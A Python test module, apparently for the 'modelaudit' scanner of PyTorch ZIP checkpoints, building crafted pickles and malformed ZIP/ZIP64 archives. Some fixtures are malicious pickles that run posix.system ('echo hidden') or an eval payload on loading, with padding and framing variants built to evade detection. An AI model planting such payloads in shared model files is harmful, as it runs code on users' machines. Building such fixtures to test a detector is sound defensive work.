import base64
import binascii
import hashlib
import io
import json
import os
import pickle
import pickletools
import random
import stat
import struct
import subprocess
import sys
import tempfile
import time
import tracemalloc
import urllib.request
import warnings
import zipfile
import zlib
from collections.abc import Callable, Iterator
from contextlib import suppress
from functools import partial
from importlib import metadata as importlib_metadata
from itertools import pairwise
from pathlib import Path
from types import ModuleType
from typing import IO, Any, BinaryIO, cast
from unittest.mock import create_autospec

import pytest
from modelaudit_picklescan import _storage_literals
from modelaudit_picklescan import api as picklescan_api
from modelaudit_picklescan.api import _source_backed_import_requires_initialization_proof
from modelaudit_picklescan.call_graph import (
    _clear_source_sensitive_caches,
    import_only_module_requires_origin_review,
    module_initialization_is_proven_inert,
    module_is_loaded_without_import_hooks,
)

from modelaudit.cache import get_cache_manager, reset_cache_manager
from modelaudit.cache.cache_policy import should_cache_scan_result
from modelaudit.config import ModelAuditConfig, set_config
from modelaudit.core import determine_exit_code, scan_model_directory_or_file, scan_model_streaming
from modelaudit.detectors import jit_script as jit_script_module
from modelaudit.detectors import network_comm as network_comm_module
from modelaudit.detectors.suspicious_symbols import CVE_COMBINED_PATTERNS
from modelaudit.rules import RuleRegistry, Severity
from modelaudit.scanner_results import (
    INCONCLUSIVE_SCAN_OUTCOME,
    MEMBER_FILE_HASHES_METADATA_KEY,
    MEMBER_FILE_HASHES_OMITTED_METADATA_KEY,
    MEMBER_FILE_HASHES_TOTAL_METADATA_KEY,
    MEMBER_FILE_HASHES_TRUNCATED_METADATA_KEY,
    Check,
    ScanResult,
    mark_inconclusive_scan_result,
)
from modelaudit.scanners import pytorch_zip_scanner as pytorch_zip_scanner_module
from modelaudit.scanners.archive_dispatch import NESTED_SCAN_CALLBACK_CONFIG_KEY
from modelaudit.scanners.base import CheckStatus, IssueSeverity
from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner
from modelaudit.utils.repository_context import (
    REPOSITORY_CURRENT_FILE_CONFIG_KEY,
    REPOSITORY_FILE_INVENTORY_CONFIG_KEY,
    RepositoryFileInventory,
)
from tests.cache_lifecycle import IsolatedCacheManager
from tests.helpers import create_mock_pytorch_zip
from tests.helpers.cache import private_actionable_failed_checks as _private_actionable_failed_checks
from tests.helpers.file_creators import EvalPayload, legacy_pytorch_container_from_object_stream
from tests.helpers.file_creators import (
    pickle_binunicode as _pickle_binunicode,
)
from tests.helpers.file_creators import pickle_binunicode as _pickle_binunicode_bytes
from tests.helpers.file_creators import pickle_short_binunicode as _pickle_short_binunicode
from tests.helpers.file_creators import pickle_short_binunicode as _pickle_short_binunicode_bytes
from tests.helpers.pickle_framework import (
    _assert_shadow_framework_unpickle_executes,
    _binary_magic_tensor_storage_bytes,
    _clear_ultralytics_modules,
    _float_storage_element_count_for_bytes,
    _force_framework_metadata_unresolved,
    _frame_first_large_malicious_eval_pickle_payload,
    _frame_first_raw_storage_bytes,
    _large_proto0_system_payload,
    _pickle_binint,
    _pickle_int_tuple,
    _pickleish_tensor_storage_bytes,
    _pytorch_storage_protocol0_persistent_id_payload,
    _pytorch_storage_then_arbitrary_protocol0_persistent_id_payload,
    _require_torch_distribution,
    _shadow_framework_divergence_cases,
    _shadow_newobj_build_payload,
    _shadow_slot_state_build_payload,
    _static_getattr_protocol0_unicode_payload,
    _write_cross_module_rebind_target_package,
    _write_enum_trusted_transformers_package,
    _write_import_side_effect_transformers_package,
    _write_init_heavy_trusted_transformers_package,
    _write_init_inert_setstate_transformers_package,
    _write_rebindable_trusted_torch_utils_package,
    _write_rebindable_trusted_transformers_package,
    _write_runtime_mutable_trusted_transformers_package,
    _write_sitecustomize_trusting_site_packages,
    _yolov5n6_tensor_storage_prefix_bytes,
)
from tests.helpers.scanners import track_bytesio_close

_ASSETS_DIR = Path(__file__).resolve().parents[1] / "assets"
_HF_T10_REPO_ID = "nvidia/LocateAnything-3B"
_HF_T10_REVISION = "272068e81a31e88a48ea03c20a09decba2b62ed6"
_HF_T10_FILENAME = "training_args.bin"
_HF_T10_SHA256 = "995b5f0a2fe72453ddc8ce97e1a93747554ec3ec0ac92d86e82a57050db51b85"
_HF_T10_MAX_BYTES = 10 * 1024 * 1024
_HF_SUPRA_REPO_ID = "SupraLabs/Supra-50M-Reasoning"
_HF_SUPRA_REVISION = "8042578a94719b754b970ee4c348939e2596108f"
_HF_SUPRA_TRAINING_ARGS_SHA256 = "459235485346f0d977349a1bd9dd23917485416c223235fb6ef3d8620d0346b3"
_HF_FAIRFACE_REPO_ID = "dima806/fairface_age_image_detection"
_HF_FAIRFACE_REVISION = "4e02ab8057ea7fd74b1670940995c5dfda3e6ec0"
_HF_FAIRFACE_TRAINING_ARGS = "checkpoint-32/training_args.bin"
_HF_FAIRFACE_TRAINING_ARGS_SHA256 = "28ebf2b6dbb08045128c07625eb89924fd949f0c3794edd35784a5c320305df8"
_HF_FAIRFACE_RNG_STATE = "checkpoint-32/rng_state.pth"
_HF_FAIRFACE_RNG_STATE_SHA256 = "6b3ee827a7a00012c0a116546df467feee35e70376d81a7a85b1a70eb90414d3"
_HF_TORCHSCRIPT_QA_REPO_ID = "google-bert/bert-large-uncased"
_HF_TORCHSCRIPT_QA_REVISION = "6da4b6a26a1877e173fca3225479512db81a5e5b"
_HF_TORCHSCRIPT_ST_QA_REPO_ID = "sentence-transformers/all-MiniLM-L12-v2"
_HF_TORCHSCRIPT_ST_QA_REVISION = "a50ef00143b4d5391434df20ae11632588ac25be"
_TORCHSCRIPT_DEBUG_PKL = b"\x80\x02X\x18\x00\x00\x00FORMAT_WITH_STRING_TABLEq\x00."


def _has_network_evidence_for_url(result: ScanResult, url: str) -> bool:
    return any(
        issue.rule_code == "S310"
        and issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("type") == "explicit_network_pattern"
        and issue.details.get("pattern_type") == "url"
        and issue.details.get("matched_text") == url
        for issue in result.issues
    )


def _pickle_global(module: str, name: str) -> bytes:
    return b"c" + module.encode("ascii") + b"\n" + name.encode("ascii") + b"\n"


def _pickle_binunicode8(value: bytes) -> bytes:
    return b"\x8d" + len(value).to_bytes(8, "little") + value


def _proto0_string_literal(value: bytes) -> bytes:
    literal = value.decode("latin-1").encode("unicode_escape").replace(b"'", b"\\'")
    return b"S'" + literal + b"'\n."


def _pickle_binbytes(value: bytes, *, tail: bytes = b".") -> bytes:
    return b"B" + struct.pack("<I", len(value)) + value + tail


def _pickle_frame(payload: bytes) -> bytes:
    return b"\x95" + struct.pack("<Q", len(payload)) + payload


_IMPOSSIBLE_BINUNICODE_PREFIX = b"X" + (3_191_733_531).to_bytes(4, "little")


def _candidate_gap_prefix(prefix: bytes = _IMPOSSIBLE_BINUNICODE_PREFIX, *, padding_size: int = 70 * 1024) -> bytes:
    """Place the next operand after more decoys than the raw candidate budget permits."""
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    return prefix + decoys + b"!" * padding_size


def _storage_at_trusted_probe(payload: bytes, bytes_in_probe: int, *, prefix: bytes = b"N.") -> bytes:
    """Pad the trivial stream so the trusted probe contains exactly bytes_in_probe of payload."""
    probe_size = pytorch_zip_scanner_module._TRUSTED_STORAGE_PICKLE_PROBE_BYTES
    head = prefix.ljust(probe_size - bytes_in_probe) + payload[:bytes_in_probe]
    assert len(head) == probe_size
    return head + payload[bytes_in_probe:]


def _float_storage_persistent_id_payload_for_bytes(key: str | bytes, data: bytes) -> bytes:
    return _pytorch_storage_persistent_id_payload(
        key,
        size_opcode=_pickle_binint(_float_storage_element_count_for_bytes(data)),
    )


def _write_referenced_float_storage(model_path: Path, storage_blob: bytes, *, metadata: bytes | None = None) -> None:
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr(
            "archive/data.pkl",
            metadata if metadata is not None else _float_storage_persistent_id_payload_for_bytes("0", storage_blob),
        )
        zip_file.writestr("archive/data/0", storage_blob)


def _scan_referenced_float_storage(
    model_path: Path, storage_blob: bytes, *, pad_with: bytes | None = None
) -> ScanResult:
    if pad_with is not None:
        storage_blob += pad_with * (-len(storage_blob) % 4)
    _write_referenced_float_storage(model_path, storage_blob)
    return PyTorchZipScanner().scan(str(model_path))


def _scan_referenced_float_storage_blob(tmp_path: Path, filename: str, storage_blob: bytes) -> ScanResult:
    model_path = tmp_path / filename
    return _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")


def _assert_clean_metadata_pickle_only(result: ScanResult) -> None:
    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "clean"
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]


def _assert_storage_probe_skipped_cleanly(result: ScanResult) -> None:
    _assert_clean_metadata_pickle_only(result)
    assert not any(
        check.name == "Pickle Discovery" and check.details.get("analysis_incomplete") for check in result.checks
    )
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def _assert_incomplete_storage_discovery(result: ScanResult) -> None:
    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "Pickle Discovery"
        and check.details.get("analysis_incomplete") is True
        and "archive/data/0" in check.details.get("zip_entries", [])
        for check in result.checks
    )


def _assert_storage_probe(tmp_path: Path, storage: bytes, *, incomplete: bool, pad_with: bytes = b"!") -> None:
    result = _scan_referenced_float_storage(tmp_path / "storage.pt", storage, pad_with=pad_with)
    if incomplete:
        _assert_incomplete_storage_discovery(result)
    else:
        _assert_storage_probe_skipped_cleanly(result)


def _metadata_reduce_payload(module: str, name: str, value: bytes = b"metadata") -> bytes:
    return _pickle_global(module, name) + _pickle_binunicode(value) + b"\x85R"


def _metadata_newobj_build_payload(module: str, name: str) -> bytes:
    return _pickle_global(module, name) + b")\x81}b"


def _metadata_build_payload(module: str, name: str) -> bytes:
    return _pickle_global(module, name) + b"}b"


def _torchscript_module_build_intlist_payload() -> bytes:
    return (
        b"\x80\x02"
        + _pickle_global("__torch__", "Module")
        + b")\x81}"
        + _pickle_binunicode(b"shape")
        + _pickle_global("torch.jit._pickle", "build_intlist")
        + b"](K\x01K\x02K\x03e\x85R"
        + b"sb."
    )


def _write_torchscript_generated_module(zip_file: zipfile.ZipFile) -> None:
    zip_file.writestr(
        "archive/code/__torch__.py",
        "\n".join(
            [
                "class Module(Module):",
                "  __parameters__ = []",
                "  __buffers__ = []",
                "  training : bool",
                "  def forward(self: __torch__.Module,",
                "    x: Tensor) -> Tensor:",
                "    return x",
                "",
            ]
        ),
    )
    zip_file.writestr("archive/code/__torch__.py.debug_pkl", _TORCHSCRIPT_DEBUG_PKL)


def _hf_training_args_metadata_payload() -> bytes:
    items = [
        _metadata_newobj_build_payload("transformers.training_args", "TrainingArguments"),
        _metadata_reduce_payload("transformers.trainer_utils", "IntervalStrategy", b"steps"),
        _metadata_reduce_payload("transformers.trainer_utils", "SchedulerType", b"linear"),
        _metadata_reduce_payload("transformers.trainer_utils", "SaveStrategy", b"steps"),
        _metadata_newobj_build_payload("transformers.trainer_pt_utils", "AcceleratorConfig"),
        _metadata_reduce_payload("transformers.training_args", "OptimizerNames", b"adamw_torch"),
        _metadata_reduce_payload("transformers.trainer_utils", "HubStrategy", b"every_save"),
        _metadata_newobj_build_payload("accelerate.state", "PartialState"),
        _metadata_reduce_payload("torch", "device", b"cpu"),
        _metadata_reduce_payload("accelerate.utils.dataclasses", "DistributedType", b"NO"),
        _metadata_newobj_build_payload("accelerate.utils.dataclasses", "DeepSpeedPlugin"),
        _metadata_newobj_build_payload("transformers.integrations.deepspeed", "HfTrainerDeepSpeedConfig"),
        _pickle_global("torch", "bfloat16"),
        _metadata_newobj_build_payload("transformers.integrations.deepspeed", "HfDeepSpeedConfig"),
    ]
    return b"\x80\x02](" + b"".join(items) + b"e."


def _hf_training_args_import_only_metadata_payload() -> bytes:
    references = (
        ("accelerate.state", "PartialState"),
        ("accelerate.utils.dataclasses", "DistributedType"),
        ("torch", "device"),
        ("transformers.trainer_pt_utils", "AcceleratorConfig"),
        ("transformers.trainer_utils", "HubStrategy"),
        ("transformers.trainer_utils", "IntervalStrategy"),
        ("transformers.trainer_utils", "SaveStrategy"),
        ("transformers.trainer_utils", "SchedulerType"),
        ("transformers.training_args", "OptimizerNames"),
        ("transformers.training_args", "TrainingArguments"),
    )
    return b"\x80\x02](" + b"".join(_pickle_global(module, name) for module, name in references) + b"e."


_SAFE_NUMPY_NDARRAY_RECONSTRUCT_PAYLOAD = (
    b"\x80\x02cnumpy._core.multiarray\n_reconstruct\nq\x00cnumpy\nndarray\nq\x01K\x00\x85q\x02"
    b"c_codecs\nencode\nq\x03X\x01\x00\x00\x00bq\x04X\x06\x00\x00\x00latin1q\x05\x86q\x06"
    b"Rq\x07\x87q\x08Rq\t(K\x01K\x03\x85q\ncnumpy\ndtype\nq\x0bX\x02\x00\x00\x00u4q\x0c"
    b"\x89\x88\x87q\rRq\x0e(K\x03X\x01\x00\x00\x00<q\x0fNNNJ\xff\xff\xff\xffJ\xff\xff\xff\xff"
    b"K\x00tq\x10b\x89h\x03X\x0c\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x02\x00\x00\x00"
    b"q\x11h\x05\x86q\x12Rq\x13tq\x14b."
)
_MALFORMED_NUMPY_RECONSTRUCT_PAYLOAD = b"cnumpy._core.multiarray\n_reconstruct\n(NtR."


def _write_training_args_bin(path: Path, payload: bytes) -> None:
    with zipfile.ZipFile(path, "w") as zip_file:
        zip_file.writestr("training_args/data.pkl", payload)
        zip_file.writestr("training_args/byteorder", "little")
        zip_file.writestr("training_args/version", "3")
        zip_file.writestr("training_args/.data/serialization_id", "0" * 40)


def _preimport_rebound_subprocess_env(tmp_path: Path, site_packages: Path) -> dict[str, str]:
    customize_dir = tmp_path / "sitecustomize"
    _write_sitecustomize_trusting_site_packages(customize_dir, site_packages)
    repo_root = Path(__file__).resolve().parents[2]
    package_src = repo_root / "packages" / "modelaudit-picklescan" / "src"
    pythonpath = os.pathsep.join(
        entry
        for entry in (
            str(customize_dir),
            str(site_packages),
            str(repo_root),
            str(package_src),
            os.environ.get("PYTHONPATH", ""),
        )
        if entry
    )
    return {**os.environ, "PYTHONPATH": pythonpath}


def _download_hf_file(
    tmp_path: Path,
    *,
    repo_id: str,
    revision: str,
    filename: str,
    sha256: str,
    max_bytes: int = _HF_T10_MAX_BYTES,
) -> Path:
    url = f"https://huggingface.co/{repo_id}/resolve/{revision}/{filename}"
    request = urllib.request.Request(url, headers={"User-Agent": "modelaudit-test"})
    with urllib.request.urlopen(request, timeout=60) as response:
        payload = response.read(max_bytes + 1)
    assert len(payload) <= max_bytes
    assert hashlib.sha256(payload).hexdigest() == sha256
    path = tmp_path / filename.replace("/", "__")
    path.write_bytes(payload)
    return path


def _download_pinned_training_args(tmp_path: Path) -> Path:
    return _download_hf_file(
        tmp_path,
        repo_id=_HF_T10_REPO_ID,
        revision=_HF_T10_REVISION,
        filename=_HF_T10_FILENAME,
        sha256=_HF_T10_SHA256,
    )


_PINNED_PID_REPO_ID = "nvidia/PiD"
_PINNED_PID_REVISION = "b4887b3c8fc65277a9b7a084292bf9fc0778c5ac"
_PINNED_PID_FILENAME = "checkpoints/scale_rae/decoder/siglip2_sop14_i224_web73M_ganw3_decXL.pt"
_PINNED_PID_SIZE = 1_662_529_538
_PINNED_PID_MEMBERS = {
    "siglip2_decoder/data.pkl",
    "siglip2_decoder/version",
    "siglip2_decoder/byteorder",
    "siglip2_decoder/data/356",
}
_TASK_23_RUNTIME_CVE_IDS = frozenset(
    {
        "CVE-2025-32434",
        "CVE-2026-24747",
        "CVE-2024-5480",
        "CVE-2024-48063",
    }
)
_PYTORCH_RUNTIME_CVE_IDS = _TASK_23_RUNTIME_CVE_IDS | frozenset({"CVE-2022-45907"})


def _central_header_for_name(data: bytearray, cursor: int, member_name: str) -> int:
    while cursor < len(data) and data[cursor : cursor + 4] == b"PK\x01\x02":
        name_size, extra_size, comment_size = struct.unpack_from("<HHH", data, cursor + 28)
        name_start = cursor + 46
        name_end = name_start + name_size
        if data[name_start:name_end] == member_name.encode("utf-8"):
            return cursor
        cursor = name_end + extra_size + comment_size
    raise AssertionError(f"Unable to locate central directory entry for {member_name}")


def _corrupt_zip_member_crc(zip_path: Path, member_name: str) -> None:
    """Patch ZIP headers so one member reports an incorrect CRC without changing data."""
    with zipfile.ZipFile(zip_path, "r") as zip_file:
        info = zip_file.getinfo(member_name)
        central_directory_offset = zip_file.start_dir

    archive_bytes = bytearray(zip_path.read_bytes())
    local_crc_offset = info.header_offset + 14
    original_crc = struct.unpack_from("<I", archive_bytes, local_crc_offset)[0]
    corrupt_crc = (original_crc ^ 0xFFFFFFFF) & 0xFFFFFFFF
    struct.pack_into("<I", archive_bytes, local_crc_offset, corrupt_crc)

    cursor = _central_header_for_name(archive_bytes, central_directory_offset, member_name)
    struct.pack_into("<I", archive_bytes, cursor + 16, corrupt_crc)
    zip_path.write_bytes(archive_bytes)


def _malicious_eval_pickle_payload() -> bytes:
    return pickle.dumps({"payload": EvalPayload()})


def _large_framed_malicious_eval_pickle_payload() -> bytes:
    return pickle.dumps({"pad": b"A" * 10_000, "payload": EvalPayload()}, protocol=4)


def _large_length_prefixed_malicious_eval_pickle_payload() -> bytes:
    return b"\x80\x04B" + struct.pack("<I", 10_000) + (b"A" * 10_000) + _malicious_eval_pickle_payload()


def _malicious_proto0_system_payload() -> bytes:
    return b"cposix\nsystem\n(S'echo hidden'\ntR."


def _protocol_less_framed_malicious_storage_payload() -> bytes:
    return b"cposix\nsystem\n(S'echo hidden'\ntR" + b"\x95" + struct.pack("<Q", 100) + b"abc"


def _short_binunicode(data: bytes) -> bytes:
    assert len(data) < 256
    return b"\x8c" + bytes([len(data)]) + data + b"\x94"


def _pytorch_storage_persistent_id_payload(
    key: str | bytes,
    *,
    storage_module: str = "torch",
    storage_name: str = "FloatStorage",
    size_opcode: bytes = b"K\x01",
) -> bytes:
    if isinstance(key, str):
        key_bytes = key.encode("utf-8")
        key_opcode = _short_binunicode(key_bytes)
    else:
        key_bytes = key
        key_opcode = b"C" + bytes([len(key_bytes)]) + key_bytes + b"\x94"

    assert len(key_bytes) < 256
    return (
        b"\x80\x04("
        + _short_binunicode(b"storage")
        + _short_binunicode(storage_module.encode("utf-8"))
        + _short_binunicode(storage_name.encode("utf-8"))
        + b"\x93"
        + key_opcode
        + _short_binunicode(b"cpu")
        + size_opcode
        + b"tQ."
    )


def _pytorch_storage_binpersid_expr(
    key: str = "0",
    *,
    storage_module: str = "torch",
    storage_name: str = "LongStorage",
    location: str = "cpu",
    element_count: int = 3,
) -> bytes:
    return (
        b"("
        + _short_binunicode(b"storage")
        + _short_binunicode(storage_module.encode("ascii"))
        + _short_binunicode(storage_name.encode("ascii"))
        + b"\x93"
        + _short_binunicode(key.encode("ascii"))
        + _short_binunicode(location.encode("ascii"))
        + _pickle_binint(element_count)
        + b"tQ"
    )


def _pytorch_empty_ordered_dict_reduce_expr() -> bytes:
    return _pickle_global("collections", "OrderedDict") + b")R"


def _pytorch_rebuild_tensor_v2_payload() -> bytes:
    return (
        b"\x80\x04"
        + _pickle_global("torch._utils", "_rebuild_tensor_v2")
        + b"q\x00("
        + _pytorch_storage_binpersid_expr()
        + b"K\x00"
        + _pickle_int_tuple((3,))
        + _pickle_int_tuple((1,))
        + b"\x89"
        + _pytorch_empty_ordered_dict_reduce_expr()
        + b"tR."
    )


def _pytorch_storage_persistent_id_sequence_payload(
    keys: list[str],
    *,
    size_opcodes: dict[str, bytes] | None = None,
) -> bytes:
    payload = b"\x80\x04]("
    for key in keys:
        payload += _pytorch_storage_persistent_id_payload(
            key,
            size_opcode=(size_opcodes or {}).get(key, b"K\x01"),
        )[2:-1]
    return payload + b"e."


_ZIP64_LIMIT = 0xFFFFFFFF
_ZIP64_ENTRY_COUNT_LIMIT = 0xFFFF


def _write_sparse_pytorch_zip64_shard(path: Path, *, storage_size: int) -> None:
    """Write a sparse PyTorch ZIP with a ZIP64 streamed tensor storage member."""

    def write_local_entry(handle: IO[bytes], name: str, data: bytes) -> dict[str, Any]:
        name_bytes = name.encode("utf-8")
        offset = handle.tell()
        crc32 = zlib.crc32(data) & 0xFFFFFFFF
        handle.write(
            struct.pack(
                "<IHHHHHIIIHH",
                0x04034B50,
                20,
                0,
                0,
                0,
                0,
                crc32,
                len(data),
                len(data),
                len(name_bytes),
                0,
            )
        )
        handle.write(name_bytes)
        handle.write(data)
        return {
            "name": name,
            "crc32": crc32,
            "compressed_size": len(data),
            "uncompressed_size": len(data),
            "local_offset": offset,
            "flags": 0,
            "version_needed": 20,
        }

    def write_sparse_streamed_entry(handle: IO[bytes], name: str, size: int) -> dict[str, Any]:
        name_bytes = name.encode("utf-8")
        offset = handle.tell()
        partial_zip64_extra = struct.pack("<HHQ", 0x0001, 8, size)
        handle.write(
            struct.pack(
                "<IHHHHHIIIHH",
                0x04034B50,
                45,
                0x0008,
                0,
                0,
                0,
                0,
                0,
                0,
                len(name_bytes),
                len(partial_zip64_extra),
            )
        )
        handle.write(name_bytes)
        handle.write(partial_zip64_extra)
        data_offset = handle.tell()
        handle.seek(data_offset + size - 1)
        handle.write(b"\x00")
        handle.write(struct.pack("<IIQQ", 0x08074B50, 0, size, size))
        return {
            "name": name,
            "crc32": 0,
            "compressed_size": size,
            "uncompressed_size": size,
            "local_offset": offset,
            "flags": 0x0008,
            "version_needed": 45,
        }

    def write_central_entry(handle: IO[bytes], entry: dict[str, Any]) -> None:
        name_bytes = str(entry["name"]).encode("utf-8")
        compressed_size = int(entry["compressed_size"])
        uncompressed_size = int(entry["uncompressed_size"])
        local_offset = int(entry["local_offset"])
        zip64_values: list[int] = []
        raw_compressed_size = compressed_size
        raw_uncompressed_size = uncompressed_size
        raw_local_offset = local_offset
        if uncompressed_size >= _ZIP64_LIMIT:
            raw_uncompressed_size = _ZIP64_LIMIT
            zip64_values.append(uncompressed_size)
        if compressed_size >= _ZIP64_LIMIT:
            raw_compressed_size = _ZIP64_LIMIT
            zip64_values.append(compressed_size)
        if local_offset >= _ZIP64_LIMIT:
            raw_local_offset = _ZIP64_LIMIT
            zip64_values.append(local_offset)
        zip64_extra = b""
        if zip64_values:
            zip64_payload = b"".join(value.to_bytes(8, "little") for value in zip64_values)
            zip64_extra = struct.pack("<HH", 0x0001, len(zip64_payload)) + zip64_payload
        version_needed = int(entry["version_needed"])
        handle.write(
            struct.pack(
                "<IHHHHHHIIIHHHHHII",
                0x02014B50,
                max(45, version_needed),
                version_needed,
                int(entry["flags"]),
                0,
                0,
                0,
                int(entry["crc32"]),
                raw_compressed_size,
                raw_uncompressed_size,
                len(name_bytes),
                len(zip64_extra),
                0,
                0,
                0,
                0,
                raw_local_offset,
            )
        )
        handle.write(name_bytes)
        handle.write(zip64_extra)

    entries: list[dict[str, Any]] = []
    with path.open("wb") as handle:
        entries.append(write_local_entry(handle, "archive/version", b"3\n"))
        entries.append(write_local_entry(handle, "archive/byteorder", b"little"))
        entries.append(
            write_local_entry(
                handle,
                "archive/data.pkl",
                _pytorch_storage_persistent_id_payload(
                    "0",
                    size_opcode=_pickle_binint(storage_size // 4),
                ),
            )
        )
        entries.append(write_sparse_streamed_entry(handle, "archive/data/0", storage_size))

        central_directory_offset = handle.tell()
        for entry in entries:
            write_central_entry(handle, entry)
        central_directory_size = handle.tell() - central_directory_offset

        zip64_eocd_offset = handle.tell()
        handle.write(
            struct.pack(
                "<IQHHIIQQQQ",
                0x06064B50,
                44,
                45,
                45,
                0,
                0,
                len(entries),
                len(entries),
                central_directory_size,
                central_directory_offset,
            )
        )
        handle.write(struct.pack("<IIQI", 0x07064B50, 0, zip64_eocd_offset, 1))
        handle.write(
            struct.pack(
                "<IHHHHIIH",
                0x06054B50,
                0,
                0,
                min(len(entries), _ZIP64_ENTRY_COUNT_LIMIT),
                min(len(entries), _ZIP64_ENTRY_COUNT_LIMIT),
                min(central_directory_size, _ZIP64_LIMIT),
                _ZIP64_LIMIT,
                0,
            )
        )


def _pytorch_storage_persistent_id_payload_with_popped_key(
    key: str,
    popped_key: str,
    *,
    size_opcode: bytes = b"K\x01",
) -> bytes:
    payload = _pytorch_storage_persistent_id_payload(key, size_opcode=size_opcode)
    popped_key_bytes = popped_key.encode("utf-8")
    assert len(popped_key_bytes) < 256
    assert payload.endswith(b"Q.")
    return payload[:-2] + b"\x8c" + bytes([len(popped_key_bytes)]) + popped_key_bytes + b"\x940" + payload[-2:]


def _pytorch_storage_persistent_id_payload_with_extra_field(key: str) -> bytes:
    payload = _pytorch_storage_persistent_id_payload(key)
    assert payload.endswith(b"tQ.")
    return payload[:-3] + _short_binunicode(b"evil") + b"tQ."


def _string_storage_type_persistent_id_payload(key: str) -> bytes:
    key_bytes = key.encode("utf-8")
    assert len(key_bytes) < 256
    return (
        b"\x80\x04("
        + _short_binunicode(b"storage")
        + _short_binunicode(b"torch.FloatStorage")
        + _short_binunicode(key_bytes)
        + _short_binunicode(b"cpu")
        + b"K\x01tQ."
    )


def _short_binbytes(value: bytes) -> bytes:
    assert len(value) < 256
    return b"C" + bytes([len(value)]) + value + b"\x94"


def _fake_byte_storage_persistent_id_payload(key: str) -> bytes:
    return (
        b"\x80\x04("
        + _short_binbytes(b"storage")
        + _short_binbytes(b"FakeStorage")
        + _short_binbytes(key.encode("utf-8"))
        + _short_binbytes(b"cpu")
        + b"K\x01tQ."
    )


def _writestr_preserving_member_name(zip_file: zipfile.ZipFile, member_name: str, data: bytes) -> None:
    info = zipfile.ZipInfo("placeholder")
    info.filename = member_name
    zip_file.writestr(info, data)


def _write_zip_with_duplicate_data_pkl(zip_path: Path, first_payload: bytes, second_payload: bytes) -> None:
    with warnings.catch_warnings():
        warnings.simplefilter("ignore", UserWarning)
        with zipfile.ZipFile(zip_path, "w") as zipf:
            zipf.writestr("version", "3")
            zipf.writestr("data.pkl", first_payload)
            zipf.writestr("data.pkl", second_payload)


def _write_rebuild_tensor_v2_zip(zip_path: Path) -> None:
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3\n")
        zipf.writestr("archive/byteorder", "little")
        zipf.writestr("archive/data.pkl", _pytorch_rebuild_tensor_v2_payload())
        zipf.writestr("archive/data/0", b"\x00" * 24)


def _scan_pytorch_zip_report_dict_subprocess(path: Path) -> dict[str, Any]:
    script = "\n".join(
        [
            "import json",
            "import sys",
            "from modelaudit.scanners.pytorch_zip_scanner import PyTorchZipScanner",
            "result = PyTorchZipScanner().scan(sys.argv[1])",
            "print(json.dumps(result.to_dict(include_private_metadata=True)))",
        ]
    )
    completed = subprocess.run(
        [sys.executable, "-c", script, str(path)],
        check=True,
        capture_output=True,
        text=True,
        env={**os.environ, "PROMPTFOO_DISABLE_TELEMETRY": "1"},
    )
    return cast(dict[str, Any], json.loads(completed.stdout))


def _rebuild_tensor_v2_issue_dicts(report: dict[str, Any]) -> list[dict[str, Any]]:
    return [
        issue
        for issue in report.get("issues", [])
        if issue.get("details", {}).get("pickle_rule_code") == "NON_ALLOWLISTED_GLOBAL"
        and issue.get("details", {}).get("import_reference") == "torch._utils._rebuild_tensor_v2"
    ]


def _write_pytorch_zip_with_symlink(zip_path: Path, link_name: str, target: str | bytes) -> None:
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}))
        symlink_info = zipfile.ZipInfo(link_name)
        symlink_info.create_system = 3
        symlink_info.external_attr = (stat.S_IFLNK | 0o777) << 16
        symlink_info.compress_type = zipfile.ZIP_STORED
        zipf.writestr(symlink_info, target)


def _patch_zip_member_local_name(zip_path: Path, member_name: str, replacement: bytes) -> None:
    with zipfile.ZipFile(zip_path, "r") as zip_file:
        info = zip_file.getinfo(member_name)

    archive_bytes = bytearray(zip_path.read_bytes())
    filename_length = struct.unpack_from("<H", archive_bytes, info.header_offset + 26)[0]
    assert len(replacement) == filename_length
    filename_start = info.header_offset + 30
    archive_bytes[filename_start : filename_start + filename_length] = replacement
    zip_path.write_bytes(archive_bytes)


def _patch_zip_member_central_compressed_size(zip_path: Path, member_name: str, compressed_size: int) -> None:
    with zipfile.ZipFile(zip_path, "r") as zip_file:
        central_directory_offset = zip_file.start_dir

    archive_bytes = bytearray(zip_path.read_bytes())
    cursor = _central_header_for_name(archive_bytes, central_directory_offset, member_name)
    struct.pack_into("<I", archive_bytes, cursor + 20, compressed_size)
    zip_path.write_bytes(archive_bytes)


def _patch_zip_member_central_target_prefix(zip_path: Path, member_name: str, prefix: bytes) -> None:
    with zipfile.ZipFile(zip_path, "r") as zip_file:
        central_directory_offset = zip_file.start_dir

    archive_bytes = bytearray(zip_path.read_bytes())
    cursor = _central_header_for_name(archive_bytes, central_directory_offset, member_name)
    struct.pack_into("<I", archive_bytes, cursor + 16, zlib.crc32(prefix))
    struct.pack_into("<I", archive_bytes, cursor + 20, len(prefix))
    struct.pack_into("<I", archive_bytes, cursor + 24, len(prefix))
    zip_path.write_bytes(archive_bytes)


def _fetch_http_range(session: Any, url: str, start: int, end: int) -> bytes:
    response = session.get(url, headers={"Range": f"bytes={start}-{end}"}, timeout=120)
    response.raise_for_status()
    if response.status_code != 206:
        raise RuntimeError(f"expected HTTP 206 for range {start}-{end}, got {response.status_code}")
    return bytes(response.content)


def _pinned_pid_member_slice(tmp_path: Path) -> Path:
    requests = pytest.importorskip("requests")
    huggingface_hub = pytest.importorskip("huggingface_hub")

    url = huggingface_hub.hf_hub_url(
        _PINNED_PID_REPO_ID,
        _PINNED_PID_FILENAME,
        revision=_PINNED_PID_REVISION,
    )
    session = requests.Session()
    tail_start = max(0, _PINNED_PID_SIZE - (8 * 1024 * 1024))
